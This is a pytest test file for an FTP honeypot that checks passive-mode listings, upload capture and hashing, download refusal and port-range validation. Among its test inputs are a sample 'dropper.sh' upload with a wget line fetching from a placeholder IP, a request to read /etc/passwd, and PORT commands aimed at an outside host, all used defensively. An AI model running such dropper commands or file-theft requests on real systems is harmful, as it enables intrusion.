"""Passive mode, directory listings, and upload capture in the FTP honeypot."""

import ftplib
import hashlib
import io
import socket
import time
from unittest.mock import patch

import pytest

from core.orchestrator import DeploymentError, Orchestrator
from honeypots.ftp_honeypot.app import FTPHoneypot, parse_passive_ports


def _free_port():
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return probe.getsockname()[1]


def _free_range(count):
    """Return the first port of ``count`` consecutive free ports."""
    for start in range(21000, 60000, 37):
        sockets = []
        try:
            for port in range(start, start + count):
                candidate = socket.socket()
                sockets.append(candidate)
                candidate.bind(("127.0.0.1", port))
            return start
        except OSError:
            continue
        finally:
            for candidate in sockets:
                candidate.close()
    raise RuntimeError("no free port range found")


@pytest.fixture
def server():
    events = []
    port = _free_port()
    honeypots = []

    def start(**config):
        honeypot = FTPHoneypot(
            {"id": "ftp-passive", "type": "ftp", "port": port, "host": "127.0.0.1", **config},
            event_callback=events.append,
        )
        honeypot.start()
        honeypots.append(honeypot)
        return honeypot, port, events

    yield start
    for honeypot in honeypots:
        honeypot.stop()


def _client(port):
    client = ftplib.FTP()
    client.connect("127.0.0.1", port, timeout=5)
    client.login("anonymous", "guest@example.org")
    return client


def _wait_for(events, event_type, count=1):
    deadline = time.monotonic() + 3
    while time.monotonic() < deadline:
        found = [event for event in events if event["event_type"] == event_type]
        if len(found) >= count:
            return found
        time.sleep(0.02)
    return [event for event in events if event["event_type"] == event_type]


def test_passive_client_lists_a_directory(server):
    _, port, events = server()
    client = _client(port)
    try:
        lines = []
        client.retrlines("LIST", lines.append)
        names = client.nlst()
        client.cwd("/var/www/html")
        html = []
        client.retrlines("LIST", html.append)
    finally:
        client.quit()

    assert [line.split()[-1] for line in lines] == ["bin", "etc", "home", "var", "tmp"]
    assert all(line.startswith("drwxr-xr-x") for line in lines)
    assert names == ["bin", "etc", "home", "var", "tmp"]
    assert [(line[0], line.split()[-1]) for line in html] == [("-", "index.html"), ("-", "config.php")]
    listed = [event["data"]["directory"] for event in _wait_for(events, "ftp_directory_listing", 3)]
    assert listed == ["/", "/", "/var/www/html"]


def test_listing_dates_are_not_one_fixed_value(server):
    _, port, _ = server()
    client = _client(port)
    try:
        lines = []
        client.retrlines("LIST", lines.append)
    finally:
        client.quit()

    stamps = {" ".join(line.split()[5:8]) for line in lines}
    assert len(stamps) > 1
    assert "Jan 01 12:00" not in stamps


def test_upload_is_recorded_with_size_and_hash_and_then_listed(server):
    _, port, events = server()
    payload = b"#!/bin/sh\nwget http://198.51.100.7/x\n" * 50
    client = _client(port)
    try:
        client.cwd("/tmp")
        reply = client.storbinary("STOR dropper.sh", io.BytesIO(payload))
        names = client.nlst()
        size = client.size("dropper.sh")
    finally:
        client.quit()

    assert reply.startswith("226")
    assert names == ["dropper.sh"]
    assert size == len(payload)
    upload = _wait_for(events, "ftp_file_upload")[-1]
    assert upload["data"]["accepted"] is True
    assert upload["data"]["path"] == "/tmp/dropper.sh"
    assert upload["data"]["size"] == len(payload)
    assert upload["data"]["sha256"] == hashlib.sha256(payload).hexdigest()
    assert upload["data"]["truncated"] is False
    assert upload["data"]["complete"] is True
    assert payload[:20].decode() not in str(upload)


def test_upload_beyond_the_size_limit_is_cut_off_and_reported(server):
    _, port, events = server(max_upload_bytes=1000)
    payload = b"A" * 5000
    client = _client(port)
    try:
        with pytest.raises(ftplib.error_perm, match="552"):
            client.storbinary("STOR /tmp/big.bin", io.BytesIO(payload))
    finally:
        client.close()

    upload = _wait_for(events, "ftp_file_upload")[-1]["data"]
    assert upload["size"] == 1000
    assert upload["truncated"] is True
    assert upload["complete"] is False
    assert upload["sha256"] == hashlib.sha256(payload[:1000]).hexdigest()


def test_upload_size_limit_cannot_be_configured_above_the_hard_cap():
    honeypot = FTPHoneypot({"id": "f", "type": "ftp", "port": 1, "max_upload_bytes": 10**12})
    assert honeypot.max_upload_bytes == 16 * 1024 * 1024
    assert (
        FTPHoneypot({"id": "f", "type": "ftp", "port": 1, "max_upload_bytes": "junk"}).max_upload_bytes == 1024 * 1024
    )


def test_uploaded_content_is_not_written_to_disk(server, tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    _, port, events = server()
    marker = b"UNIQUE-UPLOAD-MARKER-7f3a9c"
    client = _client(port)
    try:
        client.storbinary("STOR /tmp/marker.bin", io.BytesIO(marker * 10))
    finally:
        client.quit()
    _wait_for(events, "ftp_file_upload")

    assert list(tmp_path.rglob("*")) == []


def test_upload_to_a_missing_directory_or_without_a_data_channel_is_refused(server):
    _, port, events = server()
    client = _client(port)
    try:
        assert client.sendcmd("TYPE I").startswith("200")
        with pytest.raises(ftplib.error_perm, match="553"):
            client.sendcmd("STOR /nope/x.bin")
        with pytest.raises(ftplib.error_temp, match="425"):
            client.sendcmd("STOR /tmp/x.bin")
        with pytest.raises(ftplib.error_temp, match="425"):
            client.sendcmd("LIST")
    finally:
        client.quit()

    uploads = [event["data"]["accepted"] for event in _wait_for(events, "ftp_file_upload", 2)]
    assert uploads == [False, False]


def test_download_is_recorded_and_refused(server):
    _, port, events = server()
    client = _client(port)
    try:
        with pytest.raises(ftplib.error_perm, match="550"):
            client.retrbinary("RETR /etc/passwd", lambda chunk: None)
        with pytest.raises(ftplib.error_perm, match="550 Failed to open file"):
            client.sendcmd("RETR /etc/nope")
    finally:
        client.quit()

    downloads = [event["data"]["path"] for event in _wait_for(events, "ftp_file_download", 2)]
    assert downloads == ["/etc/passwd", "/etc/nope"]


def test_extended_passive_mode_and_feature_list(server):
    _, port, _ = server()
    client = _client(port)
    try:
        features = client.sendcmd("FEAT")
        reply = client.sendcmd("EPSV")
        data_port = int(reply.split("|")[3])
        with socket.create_connection(("127.0.0.1", data_port), timeout=5) as data:
            client.putcmd("NLST")
            assert client.getresp().startswith("150")
            listing = b""
            while True:
                chunk = data.recv(4096)
                if not chunk:
                    break
                listing += chunk
        assert client.getresp().startswith("226")
    finally:
        client.quit()

    assert "EPSV" in features and "PASV" in features
    assert reply.startswith("229 Entering Extended Passive Mode (|||")
    assert listing.decode().split() == ["bin", "etc", "home", "var", "tmp"]


def test_active_mode_is_refused_so_the_sensor_never_connects_out(server):
    _, port, _ = server()
    client = _client(port)
    try:
        with (
            patch.object(socket.socket, "connect", side_effect=AssertionError("outbound connection attempted")),
            pytest.raises(ftplib.error_perm, match="500 Illegal PORT command"),
        ):
            client.sendcmd("PORT 198,51,100,7,31,64")
        with pytest.raises(ftplib.error_perm, match="500"):
            client.sendcmd("EPRT |1|198.51.100.7|8000|")
    finally:
        client.quit()


def test_commands_that_need_a_login_are_refused_before_it(server):
    _, port, events = server()
    client = ftplib.FTP()
    client.connect("127.0.0.1", port, timeout=5)
    try:
        for command in ("PASV", "EPSV", "LIST", "STOR x", "RETR x", "CWD /tmp", "PWD"):
            with pytest.raises(ftplib.error_perm, match="530"):
                client.sendcmd(command)
    finally:
        client.close()
    assert not any(event["event_type"] == "ftp_file_upload" for event in events)


def test_relative_paths_and_parent_directory(server):
    _, port, _ = server()
    client = _client(port)
    try:
        client.cwd("var")
        client.cwd("www/html")
        assert client.pwd() == "/var/www/html"
        client.sendcmd("CDUP")
        assert client.pwd() == "/var/www"
        client.cwd("../../../..")
        assert client.pwd() == "/"
        with pytest.raises(ftplib.error_perm, match="550"):
            client.cwd("/etc/passwd")
    finally:
        client.quit()


def test_data_ports_come_from_the_configured_range_and_are_released(server):
    start = _free_range(3)
    honeypot, port, _ = server(passive_ports=f"{start}-{start + 2}")
    client = _client(port)
    try:
        used = set()
        for _ in range(8):
            data_port = int(client.sendcmd("EPSV").split("|")[3])
            used.add(data_port)
            client.retrlines("NLST", lambda line: None)
    finally:
        client.quit()

    assert used <= {start, start + 1, start + 2}
    assert honeypot._passive_in_use == set()


def test_no_free_data_port_is_reported_and_the_session_continues(server):
    start = _free_range(1)
    _, port, _ = server(passive_ports=f"{start}-{start}")
    first, second = _client(port), _client(port)
    try:
        assert first.sendcmd("EPSV").startswith("229")
        with pytest.raises(ftplib.error_temp, match="421"):
            second.sendcmd("EPSV")
        assert second.pwd() == "/"
    finally:
        first.close()
        second.close()


def test_passive_mode_stays_off_when_only_a_bounded_range_is_published_and_none_is_configured(server):
    _, port, _ = server(passive_requires_range=True)
    client = _client(port)
    try:
        with pytest.raises(ftplib.error_perm, match="502"):
            client.sendcmd("PASV")
        with pytest.raises(ftplib.error_perm, match="502"):
            client.sendcmd("EPSV")
    finally:
        client.quit()


def test_configured_address_is_advertised_in_the_passive_reply(server):
    _, port, _ = server(passive_address="203.0.113.50")
    client = _client(port)
    try:
        reply = client.sendcmd("PASV")
    finally:
        client.close()

    assert reply.startswith("227 Entering Passive Mode (203,0,113,50,")
    assert FTPHoneypot({"id": "f", "type": "ftp", "port": 1, "passive_address": "not-an-ip"}).passive_address is None


def test_a_data_connection_from_another_address_is_dropped(server):
    honeypot, port, _ = server()
    client = _client(port)
    try:
        data_port = int(client.sendcmd("EPSV").split("|")[3])
        # The control connection claims a different client address than the
        # one that then connects to the data port.
        with patch.dict(honeypot.connections[0]["client_info"], {"ip": "203.0.113.77"}):
            with socket.create_connection(("127.0.0.1", data_port), timeout=5) as data:
                client.putcmd("NLST")
                assert client.getresp().startswith("150")
                assert data.recv(4096) == b""
            with pytest.raises(ftplib.error_temp, match="425"):
                client.getresp()
    finally:
        client.close()


@pytest.mark.parametrize(
    "value,expected",
    [
        (None, None),
        ("", None),
        ("30000-30009", (30000, 30009)),
        ([30000, 30004], (30000, 30004)),
        ("40000-40000", (40000, 40000)),
    ],
)
def test_passive_port_range_parsing(value, expected):
    assert parse_passive_ports(value) == expected


@pytest.mark.parametrize(
    "value",
    ["30000", "a-b", "30009-30000", "100-200", "30000-70000", "30000-30100", [30000], [True, 30001], {"a": 1}, 30000],
)
def test_invalid_passive_port_ranges_are_rejected(value):
    with pytest.raises(ValueError):
        parse_passive_ports(value)


@pytest.fixture
def bounded():
    with patch.dict("os.environ", {"HONEYPOT_TCP_PORT_RANGE": "12000-12009"}):
        orchestrator = Orchestrator()
        try:
            yield orchestrator
        finally:
            orchestrator.shutdown()


def test_deployment_rejects_data_ports_that_are_invalid_or_not_published(bounded):
    for passive, message in (
        ("12005", "START-END"),
        ("13000-13004", "not published"),
        ("12008-12012", "not published"),
        ("2122-2125", "not published"),
    ):
        with pytest.raises(DeploymentError, match=message):
            bounded._validate_additional_ports("ftp", {"port": 2121, "passive_ports": passive}, "new")
    bounded._validate_additional_ports("ftp", {"port": 2121, "passive_ports": "12005-12009"}, "new")
    with pytest.raises(DeploymentError, match="cannot also be one of the asset's data ports"):
        bounded._validate_additional_ports("ftp", {"port": 12005, "passive_ports": "12005-12009"}, "new")


def test_data_ports_and_other_assets_cannot_overlap(bounded):
    bounded.asset_manager.assets["http-1"] = {"type": "http", "config": {"port": 12006}}
    bounded.asset_manager.assets["ftp-1"] = {"type": "ftp", "config": {"port": 2121, "passive_ports": "12000-12003"}}
    bounded.asset_manager.assets["dns-1"] = {"type": "dns", "config": {"port": 12002}}
    try:
        with pytest.raises(DeploymentError, match="TCP port 12006 is already in use by asset http-1"):
            bounded._validate_additional_ports("ftp", {"port": 12009, "passive_ports": "12005-12007"}, "new")
        with pytest.raises(DeploymentError, match="already in use by asset ftp-1"):
            bounded._validate_additional_ports("ftp", {"port": 12009, "passive_ports": "12003-12004"}, "new")
        with pytest.raises(DeploymentError, match="TCP port 12001 is already in use by asset ftp-1"):
            bounded._check_port_conflict(12001, "new", "tcp")
        # A UDP listener on the same number does not collide with a TCP data port.
        bounded._check_port_conflict(12001, "new", "udp")
        bounded._validate_additional_ports("ftp", {"port": 2121, "passive_ports": "12000-12003"}, "ftp-1")
    finally:
        for name in ("http-1", "ftp-1", "dns-1"):
            bounded.asset_manager.assets.pop(name, None)


def test_runtime_configuration_requires_a_range_only_in_bounded_deployments(bounded):
    asset = {"id": "a", "type": "ftp", "config": {"port": 2121}}
    assert bounded._runtime_config(asset)["passive_requires_range"] is True
    with patch.dict("os.environ", {"HONEYPOT_TCP_PORT_RANGE": ""}):
        unbounded = Orchestrator()
        try:
            assert unbounded._runtime_config(asset)["passive_requires_range"] is False
        finally:
            unbounded.shutdown()
